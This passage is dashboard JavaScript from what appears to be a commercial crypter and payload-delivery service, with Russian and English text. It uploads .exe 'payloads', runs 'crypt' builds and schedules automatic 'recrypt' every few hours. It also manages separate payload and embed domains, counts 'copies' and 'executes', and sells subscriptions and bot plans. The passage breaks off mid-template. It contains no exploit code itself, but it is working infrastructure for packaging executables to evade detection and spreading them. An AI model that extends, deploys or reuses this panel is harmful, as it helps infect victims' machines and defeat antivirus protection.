    const outMeta = document.getElementById('buildOutputMeta');
    if (!pill)
        return;
    const cfg = data.config || {};
    renderBuildPayloadSelect(data.payloads || [], cfg.payload_token || '');
    const autoSel = document.getElementById('buildAutoSelect');
    if (autoSel) {
        autoSel.value = String(cfg.auto_recrypt_hours ?? data.auto_recrypt?.hours ?? 0);
        refreshCustomSelect(autoSel);
    }
    const labelInput = document.getElementById('buildLabelInput');
    if (labelInput && document.activeElement !== labelInput) {
        labelInput.value = cfg.output_label || (cfg.output?.label || '');
    }
    if (meta) {
        const parts = [];
        if (data.caller_root)
            parts.push(data.caller_root);
        if (data.go_version)
            parts.push(data.go_version);
        if (data.host_os)
            parts.push(t('build_host') + ': ' + data.host_os);
        meta.textContent = parts.length ? parts.join(' · ') : '—';
    }
    if (outMeta) {
        const lines = [];
        if (cfg.output?.token) {
            lines.push(t('build_output_slot') + ': ' + (cfg.output.label || cfg.output.token.slice(0, 12) + '…')
                + (cfg.output.file_exists ? ' · ' + fmtBytes(cfg.output.file_size) : ' (missing)'));
        }
        const autoH = parseInt(cfg.auto_recrypt_hours ?? 0, 10) || 0;
        const isRunning = _buildBusy || data.running || data.last?.status === 'running';
        if (autoH > 0) {
            lines.push(t('build_next_run') + ': ' + formatBuildNextRun(cfg.next_build_at || data.auto_recrypt?.next_build_at, isRunning));
        }
        if (cfg.payload?.token) {
            lines.push(t('build_source_hint') + ' · ' + (cfg.payload.label || cfg.payload.token.slice(0, 12)));
        }
        else if (!(data.payloads || []).length) {
            lines.push(t('build_no_payload'));
        }
        outMeta.textContent = lines.join('\n');
    }
    pill.className = 'scan-status-pill';
    if (_buildBusy || data.running) {
        pill.classList.add('busy');
        const q = data.queue || {};
        const queuedN = parseInt(q.queued ?? 0, 10) || 0;
        pill.textContent = (data.last?.status === 'queued' && queuedN > 0)
            ? t('build_running') + (queuedN > 1 ? ' · ' + queuedN : '')
            : t('build_running');
    }
    else if (!data.configured) {
        pill.classList.add('off');
        pill.textContent = t('build_not_configured');
    }
    else if (!(data.payloads || []).some(p => p.file_exists)) {
        pill.classList.add('off');
        pill.textContent = t('build_no_payload');
    }
    else {
        pill.classList.add('ready');
        pill.textContent = t('build_ready');
    }
    renderBuildVisual(data);
    buildFileChanged();
    syncBuildPollers(data);
}
async function loadBuildStatus(silent) {
    try {
        const res = await fetch(STATS_API + '?action=build_status', FETCH_OPTS);
        const text = await res.text();
        let data;
        try {
            data = JSON.parse(text);
        }
        catch (e) {
            if (!silent)
                setBuildVisual('error', 'Bad JSON');
            return null;
        }
        _buildState = data;
        renderBuildUI(data);
        if (document.getElementById('tab-build')?.classList.contains('active')) {
            maybeTriggerAutoRecrypt(data);
        }
        return data;
    }
    catch (e) {
        if (!silent)
            setBuildVisual('error', String(e.message || e));
        return null;
    }
}
function maybeTriggerAutoRecrypt(data) {
    if (_buildBusy || _autoRecryptLock || data?.running)
        return;
    const cfg = data?.config || {};
    const autoH = parseInt(cfg.auto_recrypt_hours ?? 0, 10) || 0;
    if (autoH <= 0)
        return;
    const token = cfg.payload_token || document.getElementById('buildPayloadSelect')?.value || '';
    if (!token)
        return;
    const next = cfg.next_build_at || data?.auto_recrypt?.next_build_at;
    if (!next)
        return;
    const ts = Date.parse(String(next).replace(' ', 'T') + 'Z');
    if (Number.isNaN(ts) || Date.now() < ts - 1500)
        return;
    _autoRecryptLock = true;
    runBuildToken(token).finally(() => { _autoRecryptLock = false; });
}
function loadBuild() {
    return loadBuildStatus(false);
}
async function saveCryptSettings() {
    const btn = document.getElementById('buildSaveBtn');
    if (btn)
        btn.disabled = true;
    const fd = new FormData();
    fd.append('action', 'crypt_settings');
    fd.append('payload_token', document.getElementById('buildPayloadSelect')?.value || '');
    fd.append('auto_recrypt_hours', document.getElementById('buildAutoSelect')?.value || '0');
    fd.append('output_label', document.getElementById('buildLabelInput')?.value?.trim() || '');
    try {
        const res = await fetch(STATS_API, { method: 'POST', body: fd, ...FETCH_OPTS });
        const data = await res.json();
        if (data.error) {
            alert(data.error);
            return;
        }
        _buildState = Object.assign({}, _buildState || {}, { config: data.config });
        await loadBuildStatus(false);
    }
    catch (e) {
        alert(String(e.message || e));
    }
    finally {
        if (btn)
            btn.disabled = false;
    }
}
function handleCryptDrop(e) {
    e.preventDefault();
    e.currentTarget.closest('.upload-zone')?.classList.remove('drag');
    const file = e.dataTransfer?.files?.[0];
    if (file)
        uploadCryptPayload(file);
}
async function uploadCryptPayload(file) {
    if (!file)
        return;
    const ext = (file.name.split('.').pop() || '').toLowerCase();
    if (ext !== 'exe') {
        alert('exe only');
        return;
    }
    const fd = new FormData();
    fd.append('action', 'crypt_upload');
    fd.append('file', file);
    fd.append('label', file.name);
    try {
        const res = await fetch(STATS_API, { method: 'POST', body: fd, ...FETCH_OPTS });
        const data = await res.json();
        if (data.error) {
            alert(data.error);
            return;
        }
        await loadBuildStatus(false);
    }
    catch (e) {
        alert(String(e.message || e));
    }
}
function runBuildSelected() {
    const token = document.getElementById('buildPayloadSelect')?.value || '';
    if (!token || _buildBusy || !_buildState?.can_build)
        return;
    runBuildToken(token);
}
async function runBuildToken(token) {
    if (!token || _buildBusy || !_buildState?.can_build)
        return;
    _buildBusy = true;
    renderBuildUI(Object.assign({}, _buildState, { can_build: false, running: true }));
    setBuildVisual('running');
    startBuildLivePoll();
    const fd = new FormData();
    fd.append('action', 'build_run');
    fd.append('payload_token', token);
    fd.append('output_label', document.getElementById('buildLabelInput')?.value?.trim() || '');
    try {
        const res = await fetch(STATS_API, { method: 'POST', body: fd, ...FETCH_OPTS });
        const text = await res.text();
        let data;
        try {
            data = JSON.parse(text);
        }
        catch (e) {
            setBuildVisual('error', t('build_err_step'));
            await loadBuildStatus(false);
            return;
        }
        if (data.error) {
            let msg = data.detail || data.error;
            if (data.error === 'build_not_configured')
                msg = t('build_not_configured');
            else if (data.error === 'go_not_found')
                msg = t('build_err_go');
            else if (data.error === 'build_running')
                msg = t('build_err_running');
            else if (data.error === 'build_server_busy')
                msg = t('build_err_busy');
            else if (data.error === 'build_step_failed')
                msg = t('build_err_step') + (data.detail ? ': ' + data.detail : '');
            else if (data.error === 'no_subscription')
                msg = t('scan_no_sub');
            else if (data.error === 'crypt_no_payload')
                msg = t('build_no_payload');
            setBuildVisual('error', msg);
            await loadBuildStatus(false);
            return;
        }
        await loadBuildStatus(false);
    }
    catch (e) {
        setBuildVisual('error', String(e.message || e));
        _buildBusy = false;
        stopBuildLivePoll();
        await loadBuildStatus(false);
    }
    finally {
        _buildBusy = false;
        stopBuildLivePoll();
        buildFileChanged();
        if (_buildState)
            syncBuildPollers(_buildState);
    }
}
document.addEventListener('DOMContentLoaded', () => {
    const cryptInput = document.getElementById('cryptFileInput');
    if (cryptInput) {
        cryptInput.addEventListener('change', function () {
            if (this.files[0])
                uploadCryptPayload(this.files[0]);
            this.value = '';
        });
    }
});
let _tabLoadGen = 0;
let _tabLoadTimer = null;
// @ts-nocheck
function setTabLoading(on, btn) {
    const el = document.getElementById('tabLoading');
    document.querySelectorAll('.tab-btn.is-loading').forEach(b => b.classList.remove('is-loading'));
    if (!el)
        return;
    if (on) {
        el.hidden = false;
        el.classList.add('is-on');
        if (btn)
            btn.classList.add('is-loading');
    }
    else {
        el.classList.remove('is-on');
        el.hidden = true;
    }
}
function playTabEnter(pane) {
    if (!pane)
        return;
    const reduced = window.matchMedia('(prefers-reduced-motion: reduce)').matches;
    pane.classList.remove('is-entering');
    if (reduced) {
        pane.style.opacity = '';
        return;
    }
    void pane.offsetWidth;
    pane.classList.add('is-entering');
    pane.style.opacity = '';
    const clearEnter = () => pane.classList.remove('is-entering');
    pane.addEventListener('animationend', clearEnter, { once: true });
    setTimeout(clearEnter, 320);
}
const DASH_TAB_IDS = ['home', 'stats', 'streams', 'files', 'bots', 'scan', 'build', 'plugins', 'users', 'overview', 'audit', 'tpl'];
const DASH_ADMIN_TABS = new Set(['users', 'overview', 'audit', 'tpl']);
const DASH_TAB_LOADERS = {
    home: () => loadHome(),
    files: () => loadFiles(),
    bots: () => { startBotsPoll(); return loadBots(); },
    scan: () => loadScan(),
    build: () => loadBuild(),
    streams: () => loadStreams(),
    plugins: () => loadPlugins(),
    users: () => IS_ADMIN ? loadDashUsers() : Promise.resolve(),
    overview: () => IS_ADMIN ? loadOverview() : Promise.resolve(),
    audit: () => IS_ADMIN ? loadAudit() : Promise.resolve(),
    tpl: () => loadTemplates(),
    stats: () => { loadData(); return Promise.resolve(); },
};
function dashTabStatus(name) {
    const map = window.DASH_TAB_STATUS && typeof window.DASH_TAB_STATUS === 'object' ? window.DASH_TAB_STATUS : {};
    const row = map[name];
    return row && typeof row === 'object' ? row : { status: 'ok' };
}
function dashTabIsWorks(name) {
    const st = String(dashTabStatus(name).status || 'ok').toLowerCase();
    return st === 'works' || st === 'maintenance';
}
function dashTabStop(name) {
    if (name === 'bots')
        stopBotsPoll();
}
function dashTabWorksCopy(key) {
    const ru = {
        kicker: 'Техработы',
        title: 'Раздел временно закрыт',
        text: 'Идут технические работы. Остальные вкладки работают как обычно.',
        on: 'Вкл',
        off: 'Выкл',
        gear: 'Техработы по вкладкам',
    };
    const en = {
        kicker: 'Maintenance',
        title: 'This section is temporarily closed',
        text: 'We are doing technical work. Other tabs still work as usual.',
        on: 'On',
        off: 'Off',
        gear: 'Per-tab maintenance',
    };
    const pack = (window.LANG === 'en' ? en : ru);
    const fromBoot = window.DASH_TAB_WORKS_I18N && window.DASH_TAB_WORKS_I18N[key];
    if (fromBoot && String(fromBoot) !== ('tab_works_' + key))
        return String(fromBoot);
    const s = t('tab_works_' + key);
    if (s && s !== ('tab_works_' + key))
        return s;
    return pack[key] || s;
}
function dashTabApplyWorks(name) {
    const pane = document.getElementById('tab-' + name);
    const btn = tabBtnFor(name);
    if (btn)
        btn.classList.toggle('is-works', dashTabIsWorks(name));
    if (!pane)
        return false;
    let box = pane.querySelector(':scope > .tab-works');
    if (!dashTabIsWorks(name)) {
        pane.classList.remove('is-works');
        if (box)
            box.hidden = true;
        return false;
    }
    const row = dashTabStatus(name);
    const tabName = t('tab_' + name);
    const titleRaw = String(row.title || '').trim();
    const textRaw = String(row.text || '').trim();
    const title = (titleRaw && titleRaw !== 'tab_works_title') ? titleRaw : dashTabWorksCopy('title');
    const text = (textRaw && textRaw !== 'tab_works_text') ? textRaw : dashTabWorksCopy('text');
    if (!box) {
        box = document.createElement('div');
        box.className = 'tab-works';
        pane.appendChild(box);
    }
    box.hidden = false;
    box.innerHTML = `<div class="tab-works-card">
    <div class="tab-works-ico" aria-hidden="true">
      <svg width="22" height="22" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.8" stroke-linecap="round" stroke-linejoin="round">
        <path d="M14.7 6.3a1 1 0 0 0 0 1.4l1.6 1.6a1 1 0 0 0 1.4 0l3.77-3.77a6 6 0 0 1-7.94 7.94l-6.91 6.91a2.12 2.12 0 0 1-3-3l6.91-6.91a6 6 0 0 1 7.94-7.94l-3.76 3.76z"/>
      </svg>
    </div>
    <div class="tab-works-kicker">${escHtml(dashTabWorksCopy('kicker'))}</div>
    <div class="tab-works-tab">${escHtml(tabName === ('tab_' + name) ? name : tabName)}</div>
    <h2 class="tab-works-title">${escHtml(title)}</h2>
    <p class="tab-works-text">${escHtml(text)}</p>
  </div>`;
    pane.classList.add('is-works');
    return true;
}
function dashTabPaintWorksMarks() {
    DASH_TAB_IDS.forEach((id) => {
        const btn = tabBtnFor(id);
        if (btn)
            btn.classList.toggle('is-works', dashTabIsWorks(id));
    });
    renderTabWorksGear();
}
function renderTabWorksGear() {
    const box = document.getElementById('gearTabWorks');
    if (!box || !window.IS_ADMIN)
        return;
    const ids = DASH_TAB_IDS.filter((id) => isDashTabAllowed(id));
    box.innerHTML = ids.map((id) => {
        const on = dashTabIsWorks(id);
        return `<div class="gear-tab-works${on ? ' is-on' : ''}">
      <span>${escHtml(t('tab_' + id))}</span>
      <button type="button" class="gear-tab-works-btn" data-tab="${escAttr(id)}">${escHtml(on ? dashTabWorksCopy('on') : dashTabWorksCopy('off'))}</button>
    </div>`;
    }).join('');
    box.querySelectorAll('.gear-tab-works-btn').forEach((btn) => {
        btn.addEventListener('click', (e) => {
            e.preventDefault();
            e.stopPropagation();
            toggleTabWorks(btn.getAttribute('data-tab'));
        });
    });
}
async function toggleTabWorks(name) {
    if (!window.IS_ADMIN || !name)
        return;
    const next = dashTabIsWorks(name) ? 'ok' : 'works';
    const fd = new FormData();
    fd.append('action', 'tab_status_save');
    fd.append('tab', name);
    fd.append('status', next);
    try {
        const res = await fetch(STATS_API, { method: 'POST', body: fd, ...FETCH_OPTS });
        const data = await res.json();
        if (!data.ok)
            return;
        window.DASH_TAB_STATUS = data.tabs || window.DASH_TAB_STATUS || {};
        dashTabPaintWorksMarks();
        const current = document.querySelector('.tab-pane.active')?.id?.replace(/^tab-/, '');
        if (current !== name)
            return;
        if (dashTabApplyWorks(name)) {
            dashTabStop(name);
            const pane = document.getElementById('tab-' + name);
            if (pane)
                pane.style.opacity = '';
            return;
        }
        const pane = document.getElementById('tab-' + name);
        if (pane)
            pane.classList.remove('is-works');
        const load = DASH_TAB_LOADERS[name];
        if (load)
            load();
    }
    catch (e) { }
}
function dashTabStorageKey() {
    return `sid_tab_u${MY_TG_ID || 0}`;
}
function isDashTabAllowed(name) {
    if (!DASH_TAB_IDS.includes(name))
        return false;
    if (DASH_ADMIN_TABS.has(name) && !IS_ADMIN)
        return false;
    return !!document.getElementById('tab-' + name);
}
function tabBtnFor(name) {
    return [...document.querySelectorAll('.tab-btn')].find(b => (b.getAttribute('onclick') || '').includes(`'${name}'`)) || null;
}
function saveDashTab(name) {
    if (!isDashTabAllowed(name))
        return;
    try {
        localStorage.setItem(dashTabStorageKey(), name);
    }
    catch (e) { }
}
async function restoreInitialTab() {
    let name = 'stats';
    let saved = null;
    try {
        saved = localStorage.getItem(dashTabStorageKey());
        if (saved && isDashTabAllowed(saved))
            name = saved;
    }
    catch (e) { }
    if (NEEDS_ONBOARDING && !saved) {
        name = 'home';
    }
    else if (!NEEDS_ONBOARDING && name === 'home') {
        name = saved && saved !== 'home' && isDashTabAllowed(saved) ? saved : 'stats';
    }
    const current = document.querySelector('.tab-pane.active')?.id?.replace(/^tab-/, '');
    if (current === name) {
        syncIslandLabel(tabBtnFor(name));
        syncStatsChrome(name);
        dashTabPaintWorksMarks();
        if (dashTabApplyWorks(name))
            return;
        if (name === 'stats')
            loadData();
        else if (name === 'home')
            loadHome();
        return;
    }
    const btn = tabBtnFor(name);
    await switchTab(name, btn);
}
function syncStatsChrome(name) {
    const tab = name || document.querySelector('.tab-pane.active')?.id?.replace(/^tab-/, '');
    const on = tab === 'stats';
    const bar = document.getElementById('headerStatsFilters');
    const tools = document.getElementById('gearStatsTools');
    const tbFilters = document.getElementById('statsToolbarFilters');
    if (bar && tbFilters) {
        if (on) {
            while (bar.firstChild)
                tbFilters.appendChild(bar.firstChild);
            bar.hidden = true;
        }
        else {
            while (tbFilters.firstChild)
                bar.appendChild(tbFilters.firstChild);
            bar.hidden = true;
        }
    }
    if (tools)
        tools.hidden = !on;
}
function syncIslandLabel(btn) {
    const el = document.getElementById('islandNow');
    if (!el)
        return;
    const active = btn && btn.classList ? btn : document.querySelector('#tabsNav .tab-btn.active');
    const label = active ? String(active.textContent || '').replace(/\s+/g, ' ').trim() : '';
    if (label)
        el.textContent = label;
}
function setIslandOpen(open) {
    const island = document.getElementById('dashIsland');
    const tog = document.getElementById('islandToggle');
    if (!island)
        return;
    island.classList.toggle('is-open', !!open);
    if (tog)
        tog.setAttribute('aria-expanded', open ? 'true' : 'false');
    try {
        localStorage.setItem('dash-island', open ? '1' : '0');
    }
    catch (e) { }
}
function toggleIsland() {
    const island = document.getElementById('dashIsland');
    if (!island)
        return;
    setIslandOpen(!island.classList.contains('is-open'));
}
function setGearOpen(open) {
    const wrap = document.getElementById('headerGear');
    const menu = document.getElementById('gearMenu');
    const btn = document.getElementById('gearBtn');
    if (!wrap || !menu)
        return;
    wrap.classList.toggle('is-open', !!open);
    menu.hidden = !open;
    if (btn)
        btn.setAttribute('aria-expanded', open ? 'true' : 'false');
    if (open)
        setFeedOpen(false);
}
function toggleGearMenu(ev) {
    if (ev)
        ev.stopPropagation();
    const wrap = document.getElementById('headerGear');
    setGearOpen(!wrap?.classList.contains('is-open'));
}
function resizeStatsChart() {
    if (!chartInst)
        return;
    requestAnimationFrame(() => {
        chartInst.resize();
        setTimeout(() => { if (chartInst)
            chartInst.resize(); }, 220);
    });
}
function clearZoomedStatLayout() {
    const board = document.getElementById('statsBoard');
    if (board) {
        board.style.height = '';
        board.style.maxHeight = '';
    }
    document.querySelectorAll('#tab-stats .stats-board > .card').forEach((c) => {
        c.style.height = '';
        c.style.maxHeight = '';
    });
    document.querySelectorAll('#tab-stats .tbl-wrap, #tab-stats .country-list, #tab-stats .chart-wrap, #tab-stats .os-board-body').forEach((el) => {
        el.style.height = '';
        el.style.maxHeight = '';
    });
}
function layoutZoomedStat() {
    const tab = document.getElementById('tab-stats');
    const box = tab?.querySelector('.stats-board > .card.is-zoomed');
    if (!tab?.classList.contains('has-zoomed') || !box) {
        clearZoomedStatLayout();
        return;
    }
    const board = box.closest('.stats-board');
    const top = (board || box).getBoundingClientRect().top;
    const h = Math.max(240, Math.floor(window.innerHeight - top - 16));
    if (board) {
        board.style.height = h + 'px';
        board.style.maxHeight = h + 'px';
    }
    box.style.height = h + 'px';
    box.style.maxHeight = h + 'px';
    const head = box.querySelector('.card-head');
    const fill = box.querySelector('.tbl-wrap, .country-list, .chart-wrap, .os-board-body');
    if (fill) {
        const bh = Math.max(160, h - (head ? head.offsetHeight : 0));
        fill.style.height = bh + 'px';
        fill.style.maxHeight = bh + 'px';
    }
}
function applyStatZoom(id, on) {
    const btn = document.querySelector('.stat-zoom[data-zoom="' + id + '"]');
    const box = btn?.closest('.card, .delivery-ring');
    if (!btn || !box)
        return;
    const board = box.closest('.stats-board');
    if (on && board) {
        board.querySelectorAll('.is-zoomed').forEach((el) => {
            if (el === box)
                return;
            el.classList.remove('is-zoomed');
            const other = el.querySelector('.stat-zoom');
            if (other) {
                other.setAttribute('aria-expanded', 'false');
                if (other.dataset.labelOn)
                    other.title = other.dataset.labelOn;
            }
        });
    }
    box.classList.toggle('is-zoomed', !!on);
    btn.setAttribute('aria-expanded', on ? 'true' : 'false');
    const label = on ? btn.dataset.labelOff : btn.dataset.labelOn;
    if (label)
        btn.title = label;
    const zoomed = !!(board && board.querySelector('.is-zoomed'));
    if (board)
        board.classList.toggle('has-zoomed', zoomed);
    document.getElementById('tab-stats')?.classList.toggle('has-zoomed', zoomed);
    if (!zoomed)
        clearZoomedStatLayout();
    requestAnimationFrame(() => {
        layoutZoomedStat();
        if (id === 'chart')
            resizeStatsChart();
    });
}
function collapseAllStatZoom() {
    document.querySelectorAll('#tab-stats .is-zoomed').forEach((box) => {
        const btn = box.querySelector('.stat-zoom');
        const id = btn?.dataset.zoom;
        if (id)
            applyStatZoom(id, false);
    });
}
function setFeedOpen(open) {
    const pop = document.getElementById('feedPop');
    const btn = document.getElementById('feedLaunch');
    const gear = document.getElementById('headerGear');
    const toolbar = document.getElementById('statsToolbar');
    const statsTab = document.getElementById('tab-stats');
    if (!pop)
        return;
    pop.hidden = !open;
    gear?.classList.toggle('feed-open', !!open);
    if (btn)
        btn.setAttribute('aria-expanded', open ? 'true' : 'false');
    if (open && statsTab?.classList.contains('active') && toolbar) {
        toolbar.appendChild(pop);
        pop.classList.add('feed-pop-stats');
    }
    else {
        pop.classList.remove('feed-pop-stats');
        if (gear && pop.parentElement !== gear)
            gear.appendChild(pop);
    }
}
function bindFeedLaunch() {
    const btn = document.getElementById('feedLaunch');
    if (!btn || btn.dataset.bound)
        return;
    btn.dataset.bound = '1';
    btn.addEventListener('click', (e) => {
        e.stopPropagation();
        const pop = document.getElementById('feedPop');
        const next = !!pop?.hidden;
        setGearOpen(false);
        setFeedOpen(next);
    });
}
function bindStatZoom() {
    document.querySelectorAll('.stat-zoom').forEach((btn) => {
        if (btn.dataset.bound)
            return;
        btn.dataset.bound = '1';
        btn.addEventListener('click', (e) => {
            e.stopPropagation();
            const id = btn.dataset.zoom;
            const box = btn.closest('.card, .delivery-ring');
            if (!id || !box)
                return;
            applyStatZoom(id, !box.classList.contains('is-zoomed'));
        });
    });
    if (!window._statZoomResizeBound) {
        window._statZoomResizeBound = true;
        window.addEventListener('resize', () => {
            if (document.getElementById('tab-stats')?.classList.contains('has-zoomed'))
                layoutZoomedStat();
        });
    }
}
function bindHeaderChrome() {
    const tog = document.getElementById('islandToggle');
    if (tog && !tog.dataset.bound) {
        tog.dataset.bound = '1';
        tog.addEventListener('click', (e) => { e.stopPropagation(); toggleIsland(); });
    }
    const gear = document.getElementById('gearBtn');
    if (gear && !gear.dataset.bound) {
        gear.dataset.bound = '1';
        gear.addEventListener('click', toggleGearMenu);
    }
    if (!document.documentElement.dataset.islandBound) {
        document.documentElement.dataset.islandBound = '1';
        document.addEventListener('click', (e) => {
            if (!e.target.closest('#dashIsland'))
                setIslandOpen(false);
            if (!e.target.closest('#headerGear'))
                setGearOpen(false);
            if (!e.target.closest('#feedPop') && !e.target.closest('#feedLaunch') && !e.target.closest('#statsRecentBtn'))
                setFeedOpen(false);
        });
    }
    try {
        if (localStorage.getItem('dash-island') === '1')
            setIslandOpen(true);
    }
    catch (e) { }
    syncIslandLabel();
    syncStatsChrome();
    dashTabPaintWorksMarks();
}
async function switchTab(name, btn) {
    const pane = document.getElementById('tab-' + name);
    if (!pane)
        return;
    const prev = document.querySelector('.tab-pane.active');
    if (prev === pane)
        return;
    saveDashTab(name);
    const prevName = prev?.id?.replace(/^tab-/, '') || '';
    if (prevName && prevName !== name)
        dashTabStop(prevName);
    const gen = ++_tabLoadGen;
    if (_tabLoadTimer) {
        clearTimeout(_tabLoadTimer);
        _tabLoadTimer = null;
    }
    setTabLoading(false);
    document.querySelectorAll('.tab-btn').forEach(b => b.classList.remove('active'));
    if (btn)
        btn.classList.add('active');
    syncIslandLabel(btn);
    syncStatsChrome(name);
    if (prev) {
        prev.classList.remove('active', 'items-animate', 'is-entering', 'is-first-reveal', 'is-awaiting');
        prev.style.opacity = '';
        if (prev.id === 'tab-stats') {
            collapseAllStatZoom();
            prev.classList.remove('has-zoomed');
            clearZoomedStatLayout();
        }
    }
    pane.classList.remove('is-entering', 'is-first-reveal', 'items-animate', 'is-awaiting');
    pane.classList.add('active', 'is-revealed', 'is-alive');
    pane.style.opacity = '0';
    if (dashTabApplyWorks(name)) {
        pane.style.opacity = '';
        playTabEnter(pane);
        return;
    }
    const load = DASH_TAB_LOADERS[name] || (() => Promise.resolve());
    if (name === 'stats') {
        playTabEnter(pane);
        requestAnimationFrame(() => { if (chartInst)
            chartInst.resize(); });
        window.dispatchEvent(new Event('scroll'));
        load();
        return;
    }
    pane.classList.add('is-awaiting');
    _tabLoadTimer = setTimeout(() => {
        if (gen !== _tabLoadGen)
            return;
        setTabLoading(true, btn);
    }, 140);
    revealTabPane(name);
    try {
        await load();
    }
    finally {
        if (_tabLoadTimer) {
            clearTimeout(_tabLoadTimer);
            _tabLoadTimer = null;
        }
        if (gen !== _tabLoadGen)
            return;
        setTabLoading(false);
        pane.classList.remove('is-awaiting');
        markTabItemsEntered(pane);
        pane.dataset.tabReady = '1';
        playTabEnter(pane);
    }
}
async function loadOverview() {
    if (!IS_ADMIN)
        return;
    const period = document.getElementById('overviewPeriod')?.value || '30';
    const res = await fetch(`${STATS_API}?action=admin_overview&period=${period}`, FETCH_OPTS);
    const data = await res.json();
    const body = document.getElementById('overviewBody');
    if (!(data.users || []).length) {
        body.innerHTML = '<tr><td colspan="7" class="dash-empty">' + escHtml(t('no_clients')) + '</td></tr>';
        return;
    }
    body.innerHTML = data.users.map((u, i) => `<tr class="tab-item-in" style="--i:${i}">
    <td><b>${escHtml(u.username)}</b><div class="td-dim" style="font-size:11px">${escHtml(u.label || '')}</div></td>
    <td class="td-num">${u.file_count || 0}</td>
    <td class="td-num">${u.stream_count || 0}</td>
    <td class="td-num">${u.views || 0}</td>
    <td class="td-num">${u.copies || 0}</td>
    <td class="td-num">${u.executes || 0}</td>
    <td class="td-dim" style="font-size:11px">${+u.active ? (u.expires_at || '').slice(0, 10) : '—'}</td>
  </tr>`).join('');
}
async function loadAudit() {
    if (!IS_ADMIN)
        return;
    const res = await fetch(`${STATS_API}?action=audit_log`, FETCH_OPTS);
    const data = await res.json();
    document.getElementById('auditBody').innerHTML = (data.log || []).length
        ? data.log.map((r, i) => `<tr class="tab-item-in" style="--i:${Math.min(i, 18)}">
        <td class="td-dim" style="font-size:11px">${(r.created_at || '').slice(0, 16)}</td>
        <td>${escHtml(r.username)}</td>
        <td class="mono">${escHtml(r.action)}</td>
        <td class="td-dim">${escHtml(r.details || '')}</td>
      </tr>`).join('')
        : '<tr><td colspan="4" class="dash-empty">' + escHtml(t('no_audit')) + '</td></tr>';
}
const DOMAIN = typeof SITE_ORIGIN !== 'undefined' && SITE_ORIGIN ? SITE_ORIGIN : location.origin;
// @ts-nocheck
function originScheme() {
    const m = String(DOMAIN).match(/^(https?:)/i);
    return (m ? m[1] : location.protocol.replace(/:$/, '')) + '//';
}
function hostFromOrigin(origin) {
    return String(origin || DOMAIN).replace(/^https?:\/\//, '');
}
function originForHost(host) {
    const h = String(host || '').replace(/^https?:\/\//, '');
    return originScheme() + (h || hostFromOrigin(DOMAIN));
}
function streamHosts(domainIds, payloadOverride, embedOverride) {
    const scriptRows = embedPanelDomains();
    const allow = new Set(scriptRows.map(d => d.domain));
    const ids = (domainIds || []).map(d => String(d || '').trim()).filter(d => d && (!allow.size || allow.has(d)));
    const userScript = (_userDomains || []).find(d => {
        const k = String(d.kind || 'embed');
        return k !== 'payload' && k !== 'admin' && k !== 'bridge';
    });
    const panelScript = scriptRows[0];
    const pickScript = (h) => {
        const x = String(h || '').replace(/^https?:\/\//, '').trim();
        if (!x)
            return '';
        if (allow.size && !allow.has(x))
            return '';
        return x;
    };
    const embed = pickScript(userScript && userScript.domain)
        || pickScript(embedOverride)
        || ids[0]
        || (panelScript && panelScript.domain)
        || pickScript(_embedHost)
        || '';
    const payload = payloadOverride || ((_userDomains || []).find(d => String(d.kind || '') === 'payload') || {}).domain || _payloadHost || '';
    return { embed, payload };
}
async function loadDashUsers() {
    if (!IS_ADMIN)
        return;
    try {
        const res = await fetch(`${STATS_API}?action=dash_users`, FETCH_OPTS);
        const data = await res.json();
        renderDashUsers(data.users || []);
    }
    catch (e) {
        document.getElementById('dashUsersBody').innerHTML =
            '<tr><td colspan="9" style="color:#666;text-align:center;padding:24px">' + escHtml(t('error_load')) + '</td></tr>';
    }
}
function renderDashUsers(list) {
    document.getElementById('cntDashUsers').textContent = list.length;
    if (!list.length) {
        document.getElementById('dashUsersBody').innerHTML =
            '<tr><td colspan="9" class="dash-empty">' + escHtml(t('no_users')) + '</td></tr>';
        return;
    }
    document.getElementById('dashUsersBody').innerHTML = list.map((u, i) => {
        const exp = u.expires_at ? u.expires_at.slice(0, 16) : '—';
        const active = +u.active;
        const botExp = u.bot_expires_at ? String(u.bot_expires_at).slice(0, 16) : '—';
        const botActive = +u.bot_active;
        const ipLabel = u.allowed_ip ? escHtml(u.allowed_ip) : '<span class="dash-muted">—</span>';
        return `
      <tr class="tab-item-in" style="--i:${i}">
        <td class="mono">${escHtml(u.username)}${u.role === 'admin' ? ' <span style="color:#666">(admin)</span>' : ''}</td>
        <td>${escHtml(u.label || '—')}</td>
        <td class="mono td-dim">${ipLabel}</td>
        <td class="td-dim">${u.tg_id}</td>
        <td>${active ? '<span style="color:#bbb">' + escHtml(t('sub_active_short')) + '</span>' : '<span style="color:#666">' + escHtml(t('sub_no')) + '</span>'}</td>
        <td class="td-dim">${exp}</td>
        <td class="td-num">${u.file_count || 0}</td>
        <td>
          <div>${botActive ? '<span style="color:#bbb">' + escHtml(t('sub_active_short')) + '</span>' : '<span style="color:#666">' + escHtml(t('sub_no')) + '</span>'}</div>
          <div class="td-dim" style="font-size:11px">${escHtml(botExp)}${u.bot_count ? ' · ' + u.bot_count : ''}</div>
        </td>
        <td>
          <div class="stream-actions">
            <button onclick="setDashUserIp(${u.id}, '${escHtml(u.username)}', '${escHtml(u.allowed_ip || '')}')">${escHtml(t('set_ip'))}</button>
              <select class="dash-select" style="min-width:110px;padding:5px 28px 5px 8px;min-height:30px;font-size:11px" onchange="grantSub(${u.id}, this.value); this.value=''">
              <option value="">${escHtml(t('add_subscription'))}</option>
              <option value="1">${escHtml(t('plan_1day'))}</option>
              <option value="week">${escHtml(t('plan_week'))}</option>
              <option value="2weeks">${escHtml(t('plan_2weeks'))}</option>
              <option value="month">${escHtml(t('plan_month'))}</option>
              <option value="3months">${escHtml(t('plan_3months'))}</option>
            </select>
            <span class="sub-days-wrap" title="${escHtml(t('grant_sub_days'))}">
              <input type="number" min="1" max="9999" class="sub-days-in" placeholder="${escHtml(t('sub_days_short'))}" aria-label="${escHtml(t('grant_sub_days'))}">
              <button type="button" class="sub-days-btn" onclick="grantSubDays(${u.id}, this.previousElementSibling.value, this.previousElementSibling)">+</button>
            </span>
            <select class="dash-select" style="min-width:110px;padding:5px 28px 5px 8px;min-height:30px;font-size:11px" onchange="grantBotSub(${u.id}, this.value); this.value=''">
              <option value="">${escHtml(t('add_bot_subscription'))}</option>
              <option value="1">${escHtml(t('plan_1day'))}</option>
              <option value="week">${escHtml(t('plan_week'))}</option>
              <option value="2weeks">${escHtml(t('plan_2weeks'))}</option>
              <option value="month">${escHtml(t('plan_month'))}</option>
              <option value="3months">${escHtml(t('plan_3months'))}</option>
            </select>
